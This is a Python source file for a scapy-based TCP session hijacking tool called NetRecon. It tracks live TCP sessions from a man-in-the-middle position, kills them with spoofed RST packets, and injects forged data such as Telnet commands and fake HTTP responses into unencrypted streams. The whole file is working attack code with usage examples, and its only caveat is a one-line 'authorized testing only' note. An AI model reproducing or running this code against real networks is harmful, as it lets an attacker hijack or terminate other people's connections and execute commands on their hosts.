"""
NetRecon — TCP Session Hijacker
Monitors live TCP streams and can:
  1. Inject RST packets to terminate selected sessions
  2. Inject spoofed data into an existing TCP stream (Telnet, HTTP)

How it works (simple explanation)
-----------------------------------
Every TCP connection has a "sequence number" — a counter both sides
use to track bytes.  If we know the current sequence numbers, we can
send a packet that LOOKS like it's from one of the participants, with
our own data, and the other side will accept it as legitimate traffic.

RST injection: send a packet with the RST flag set → connection drops
Data injection: send a packet with the right sequence number and our
custom payload → the receiver processes our injected data.

⚠  Requires MITM position (ARP poisoning already active).
⚠  Works on unencrypted streams only (Telnet, plain HTTP, FTP data).
⚠  Authorized testing only.
"""

from __future__ import annotations

import threading
import time
from dataclasses import dataclass, field
from typing import Callable, Dict, List, Optional, Tuple


# ─────────────────────────────────────────────────────────────────────────────
# Session tracker
# ─────────────────────────────────────────────────────────────────────────────

@dataclass
class TCPSession:
    """Represents a tracked TCP session."""
    src_ip:    str
    src_port:  int
    dst_ip:    str
    dst_port:  int
    # Latest sequence/ack numbers seen
    seq:       int = 0
    ack:       int = 0
    state:     str = "SYN_SEEN"   # SYN_SEEN, ESTABLISHED, CLOSED
    first_seen: float = field(default_factory=time.time)
    last_seen:  float = field(default_factory=time.time)
    payload_bytes: int = 0

    @property
    def key(self) -> Tuple[str, int, str, int]:
        return (self.src_ip, self.src_port, self.dst_ip, self.dst_port)

    def __str__(self) -> str:
        return f"{self.src_ip}:{self.src_port} → {self.dst_ip}:{self.dst_port} [{self.state}]"


# ─────────────────────────────────────────────────────────────────────────────
# TCPHijacker
# ─────────────────────────────────────────────────────────────────────────────

class TCPHijacker:
    """Passive TCP stream monitor with active injection capability.

    Usage::

        hijacker = TCPHijacker("eth0", filter_port=23)  # Telnet
        hijacker.start()

        time.sleep(10)
        sessions = hijacker.get_sessions()
        if sessions:
            # Terminate the first session
            hijacker.send_rst(sessions[0])

            # Or inject data
            hijacker.inject_data(sessions[0], b"echo HACKED\\r\\n")

        hijacker.stop()

    Args:
        interface:   Network interface (must be in MITM position).
        filter_port: Only track sessions on this port (0 = all).
        on_session:  Callback when a new ESTABLISHED session is tracked.
    """

    def __init__(
        self,
        interface:   str = "eth0",
        filter_port: int = 0,
        on_session:  Optional[Callable[[TCPSession], None]] = None,
    ):
        self.interface   = interface
        self.filter_port = filter_port
        self.on_session  = on_session

        self._sniffer = None
        self._lock    = threading.Lock()
        self._running = False
        # key → TCPSession
        self._sessions: Dict[Tuple, TCPSession] = {}

    # ── Lifecycle ─────────────────────────────────────────────────────────────

    def start(self) -> None:
        """Begin passive TCP session monitoring."""
        from scapy.all import AsyncSniffer
        bpf = f"tcp port {self.filter_port}" if self.filter_port else "tcp"
        self._running = True
        self._sniffer = AsyncSniffer(
            iface=self.interface,
            filter=bpf,
            prn=self._handle,
            store=False,
        )
        self._sniffer.start()

    def stop(self) -> None:
        """Stop monitoring."""
        self._running = False
        if self._sniffer and self._sniffer.running:
            self._sniffer.stop()

    def is_running(self) -> bool:
        return bool(self._sniffer and self._sniffer.running)

    # ── Query API ─────────────────────────────────────────────────────────────

    def get_sessions(self, state: Optional[str] = "ESTABLISHED") -> List[TCPSession]:
        """Return tracked sessions filtered by state.

        Args:
            state: ``"ESTABLISHED"``, ``"SYN_SEEN"``, ``"CLOSED"``, or ``None`` for all.
        """
        with self._lock:
            sessions = list(self._sessions.values())
        if state:
            sessions = [s for s in sessions if s.state == state]
        return sorted(sessions, key=lambda s: s.last_seen, reverse=True)

    def count(self) -> int:
        with self._lock:
            return len(self._sessions)

    # ── Active injection ──────────────────────────────────────────────────────

    def send_rst(self, session: TCPSession) -> bool:
        """Send RST packets to both ends to terminate a session.

        Sends 4 RST packets (2 in each direction) for reliability.

        Args:
            session: The ``TCPSession`` to terminate.

        Returns:
            ``True`` if packets were sent without exception.

        Example::

            hijacker.send_rst(session)
        """
        try:
            from scapy.all import IP, TCP, send

            # RST to destination (terminate server-side)
            pkt_fwd = (
                IP(src=session.src_ip, dst=session.dst_ip)
                / TCP(
                    sport=session.src_port, dport=session.dst_port,
                    flags="R", seq=session.seq,
                )
            )
            # RST to source (terminate client-side)
            pkt_rev = (
                IP(src=session.dst_ip, dst=session.src_ip)
                / TCP(
                    sport=session.dst_port, dport=session.src_port,
                    flags="R", seq=session.ack,
                )
            )
            send(pkt_fwd, count=2, verbose=False, iface=self.interface)
            send(pkt_rev, count=2, verbose=False, iface=self.interface)

            with self._lock:
                s = self._sessions.get(session.key)
                if s:
                    s.state = "CLOSED"
            return True
        except Exception:
            return False

    def inject_data(self, session: TCPSession, payload: bytes) -> bool:
        """Inject arbitrary data into an established TCP stream.

        The packet appears to come from ``session.src_ip`` (the client).
        Works on unencrypted streams: Telnet, HTTP, FTP data channel.

        Args:
            session: Target ``TCPSession``.
            payload: Raw bytes to inject.

        Returns:
            ``True`` if sent successfully.

        Example::

            # Inject a Telnet command
            hijacker.inject_data(session, b"ls -la\\r\\n")

            # Inject HTTP response replacement
            hijacker.inject_data(session, b"HTTP/1.1 200 OK\\r\\nContent-Length: 6\\r\\n\\r\\nHACKED")
        """
        try:
            from scapy.all import IP, TCP, Raw, send

            pkt = (
                IP(src=session.src_ip, dst=session.dst_ip)
                / TCP(
                    sport=session.src_port, dport=session.dst_port,
                    flags="PA",  # Push + Ack
                    seq=session.seq,
                    ack=session.ack,
                )
                / Raw(load=payload)
            )
            send(pkt, verbose=False, iface=self.interface)
            # Advance sequence number
            with self._lock:
                s = self._sessions.get(session.key)
                if s:
                    s.seq += len(payload)
            return True
        except Exception:
            return False

    # ── Internal ──────────────────────────────────────────────────────────────

    def _handle(self, pkt) -> None:
        """Process each captured TCP packet."""
        try:
            from scapy.all import IP, TCP

            if not (pkt.haslayer(IP) and pkt.haslayer(TCP)):
                return

            ip  = pkt[IP]
            tcp = pkt[TCP]
            key = (ip.src, tcp.sport, ip.dst, tcp.dport)
            flags = tcp.flags

            now = time.time()
            with self._lock:
                if key not in self._sessions:
                    # Only track SYN or established
                    if not (flags & 0x02):  # No SYN — might be mid-stream
                        return
                    s = TCPSession(
                        src_ip=ip.src, src_port=tcp.sport,
                        dst_ip=ip.dst, dst_port=tcp.dport,
                        seq=tcp.seq, ack=tcp.ack,
                    )
                    self._sessions[key] = s
                else:
                    s = self._sessions[key]
                    s.last_seen = now
                    s.seq = tcp.seq
                    s.ack = tcp.ack

                # State machine
                if flags & 0x02 and flags & 0x10:  # SYN-ACK
                    s.state = "SYN_SEEN"
                elif flags & 0x10 and not (flags & 0x02):  # ACK (not SYN)
                    if s.state == "SYN_SEEN":
                        s.state = "ESTABLISHED"
                        if self.on_session:
                            try:
                                self.on_session(s)
                            except Exception:
                                pass
                elif flags & 0x01 or flags & 0x04:  # FIN or RST
                    s.state = "CLOSED"

                # Track payload
                try:
                    from scapy.all import Raw
                    if pkt.haslayer(Raw):
                        s.payload_bytes += len(pkt[Raw].load)
                except Exception:
                    pass
        except Exception:
            pass
